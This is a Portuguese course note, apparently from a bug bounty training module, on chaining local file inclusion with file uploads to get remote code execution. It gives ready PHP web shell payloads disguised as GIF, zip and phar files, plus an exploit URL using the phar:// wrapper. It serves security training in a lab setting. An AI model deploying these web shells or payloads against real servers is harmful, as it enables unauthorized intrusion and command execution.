---
tipo: curso
notion_id: 1c3b843c69aa81379b1bd90ea65a9216
fonte_url: https://app.notion.com/p/1c3b843c69aa81379b1bd90ea65a9216
titulo_original: LFI and File Uploads
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- File Inclusion
- File Inclusion Notes
tags_originais:
- Remote Code Execution
ultima_edicao_origem: '2025-03-27T17:41:10.478Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/File Inclusion/File Inclusion Notes/LFI and File Uploads 1c3b843c69aa81379b1bd90ea65a9216.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 08 - Segurança de aplicações e produtos
papel_estudo: aula
curso: Bug Bounty Course
modulo: File Inclusion
areas_relacionadas:
- area/seguranca-de-aplicacoes-e-produtos
---
# LFI and File Uploads

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#File Inclusion|Bug Bounty Course]]  ·  [[08 - Segurança de aplicações e produtos/Mapa - Segurança de aplicações e produtos|Segurança de aplicações e produtos]]

Tags: Remote Code Execution
Página: 7

**Funcionalidades de Upload de Arquivos**

Funcionalidades de upload de arquivos são comuns na maioria das aplicações web modernas, pois os usuários frequentemente precisam configurar seus perfis e uso do aplicativo web fazendo upload de seus dados. Para os atacantes, a capacidade de armazenar arquivos no servidor back-end pode ampliar a exploração de várias vulnerabilidades, como uma vulnerabilidade de inclusão de arquivos.

O módulo de Ataques de Upload de Arquivos cobre diferentes técnicas sobre como explorar formulários e funcionalidades de upload de arquivos. No entanto, para o ataque que vamos discutir nesta seção, não é necessário que o formulário de upload seja vulnerável, mas apenas permitir o upload de arquivos. Se a função vulnerável tiver capacidades de execução de código, o código no arquivo que carregamos será executado se o incluirmos, independentemente da extensão ou tipo do arquivo. Por exemplo, podemos fazer o upload de um arquivo de imagem (por exemplo, `image.jpg`) e armazenar um código PHP de web shell dentro dele 'em vez dos dados da imagem', e se o incluirmos através da vulnerabilidade de LFI, o código PHP será executado e teremos execução remota de código.

Como mencionado na primeira seção, as seguintes funções permitem a execução de código com inclusão de arquivos, qualquer uma das quais funcionaria com os ataques da seção:

| Função | Ler Conteúdo | Executar Código | URL Remoto |
| --- | --- | --- | --- |
| PHP `include()` / `include_once()` | ✅ | ✅ | ✅ |
| PHP `require()` / `require_once()` | ✅ | ✅ | ❌ |
| NodeJS `res.render()` | ✅ | ✅ | ❌ |
| Java `import` | ✅ | ✅ | ✅ |
| .NET `include` | ✅ | ✅ | ✅ |

---

**Upload de Imagens**

O upload de imagens é muito comum na maioria das aplicações web modernas, já que o upload de imagens é amplamente considerado seguro se a função de upload for codificada de forma segura. No entanto, como discutido anteriormente, a vulnerabilidade, neste caso, não está no formulário de upload, mas na funcionalidade de inclusão de arquivos.

**Criando uma Imagem Maliciosa**

O primeiro passo é criar uma imagem maliciosa contendo um código PHP de web shell que ainda se pareça e funcione como uma imagem. Assim, usaremos uma extensão de imagem permitida no nome do nosso arquivo (por exemplo, `shell.gif`) e também devemos incluir os bytes mágicos da imagem no início do conteúdo do arquivo (por exemplo, `GIF8`), caso o formulário de upload verifique tanto a extensão quanto o tipo de conteúdo. Podemos fazer isso da seguinte forma:

```bash
bashCopy code
Gabriel D@htb[/htb]$ echo 'GIF8<?php system($_GET["cmd"]); ?>' > shell.gif

```

Esse arquivo por si só é completamente inofensivo e não afetaria as aplicações web normais. No entanto, se o combinarmos com uma vulnerabilidade de LFI, podemos conseguir a execução remota de código.

**Caminho do Arquivo Carregado**

![[99 - Anexos/GDS Defence/attachments/5d04b63f-96b3-4475-9598-9c28f7f69cea/Untitled.png]]

Depois de fazer o upload do nosso arquivo, tudo o que precisamos fazer é incluí-lo através da vulnerabilidade LFI. Para incluir o arquivo carregado, precisamos saber o caminho do nosso arquivo carregado. Na maioria dos casos, especialmente com imagens, obteremos acesso ao nosso arquivo carregado e podemos obter seu caminho a partir de sua URL. No nosso caso, se inspecionarmos o código-fonte após o upload da imagem, podemos obter sua URL:

```html
<img src="/profile_images/shell.gif" class="profile-image" id="profile-image">
```

Nota: Podemos usar `/profile_images/shell.gif` para o caminho do arquivo. Se não soubermos onde o arquivo foi carregado, podemos fazer fuzzing para um diretório de uploads e depois fazer fuzzing para nosso arquivo carregado, embora isso nem sempre funcione, pois algumas aplicações web escondem adequadamente os arquivos carregados.

Com o caminho do arquivo carregado em mãos, tudo o que precisamos fazer é incluir o arquivo carregado na função vulnerável a LFI, e o código PHP deve ser executado, como segue:

![[99 - Anexos/GDS Defence/attachments/d0d22a34-aead-4ef1-8315-7c3bed62b930/Untitled.png]]

---

**Upload de Arquivos Zip**

Como mencionado anteriormente, a técnica acima é muito confiável e deve funcionar na maioria dos casos e com a maioria dos frameworks web, desde que a função vulnerável permita a execução de código. Existem algumas outras técnicas específicas para PHP que utilizam wrappers PHP para alcançar o mesmo objetivo. Essas técnicas podem ser úteis em casos específicos onde a técnica acima não funciona.

Podemos utilizar o wrapper zip para executar código PHP. No entanto, esse wrapper não está habilitado por padrão, então esse método pode não funcionar sempre. Para isso, começamos criando um script PHP de web shell e compactando-o em um arquivo zip (nomeado `shell.jpg`), como segue:

```bash
Gabriel D@htb[/htb]$ echo '<?php system($_GET["cmd"]); ?>' > shell.php && zip shell.jpg shell.php
```

Nota: Mesmo que tenhamos nomeado nosso arquivo zip como `shell.jpg`, alguns formulários de upload ainda podem detectar nosso arquivo como um arquivo zip através de testes de tipo de conteúdo e desautorizar seu upload, então esse ataque tem uma chance maior de funcionar se o upload de arquivos zip for permitido.

Depois de carregar o arquivo `shell.jpg`, podemos incluí-lo com o wrapper zip como `zip://shell.jpg` e, em seguida, referir-nos a quaisquer arquivos dentro dele com `#shell.php` (codificado em URL). Finalmente, podemos executar comandos como sempre fazemos com `&cmd=id`, como segue:

![[99 - Anexos/GDS Defence/attachments/2806c55c-700f-4a66-a1c7-8c94f1f94041/Untitled.png]]

---

**Upload de Phar**

Finalmente, podemos usar o wrapper `phar://` para alcançar um resultado semelhante. Para isso, primeiro escreveremos o seguinte script PHP em um arquivo `shell.php`:

```php
<?php
$phar = new Phar('shell.phar');
$phar->startBuffering();
$phar->addFromString('shell.txt', '<?php system($_GET["cmd"]); ?>');
$phar->setStub('<?php __HALT_COMPILER(); ?>');

$phar->stopBuffering();
```

Esse script pode ser compilado em um arquivo phar que, quando chamado, escreveria um web shell em um sub-arquivo `shell.txt`, com o qual podemos interagir. Podemos compilá-lo em um arquivo phar e renomeá-lo para `shell.jpg`, como segue:

```bash
Gabriel D@htb[/htb]$ php --define phar.readonly=0 shell.php && mv shell.phar shell.jpg
```

Agora, devemos ter um arquivo phar chamado `shell.jpg`. Depois de carregá-lo na aplicação web, podemos simplesmente chamá-lo com `phar://` e fornecer seu caminho URL, e depois especificar o sub-arquivo phar com `/shell.txt` (codificado em URL) para obter a saída do comando que especificamos com `&cmd=id`, como segue:

```bash
http://<SERVER_IP>:<PORT>/index.php?language=phar://./profile_images/shell.jpg%2Fshell.txt&cmd=id
```
